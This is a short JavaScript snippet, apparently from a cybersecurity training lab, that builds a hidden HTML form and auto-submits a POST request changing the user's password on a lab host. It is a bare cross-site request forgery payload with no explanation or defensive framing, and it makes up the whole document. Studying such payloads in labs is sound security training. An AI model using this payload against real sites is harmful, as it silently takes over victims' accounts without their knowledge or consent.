var f = document.createElement('form');
f.method = 'POST';
f.action = 'http://web.um60kmhd9ikszuspfz2w.labs.cyber-ed.space/main.php';
var a = document.createElement('input'); a.type = 'hidden'; a.name = 'action'; a.value = 'change_password';
var p = document.createElement('input'); p.type = 'hidden'; p.name = 'new_password'; p.value = 'alisa456';
f.appendChild(a); f.appendChild(p);
document.body.appendChild(f);
f.submit();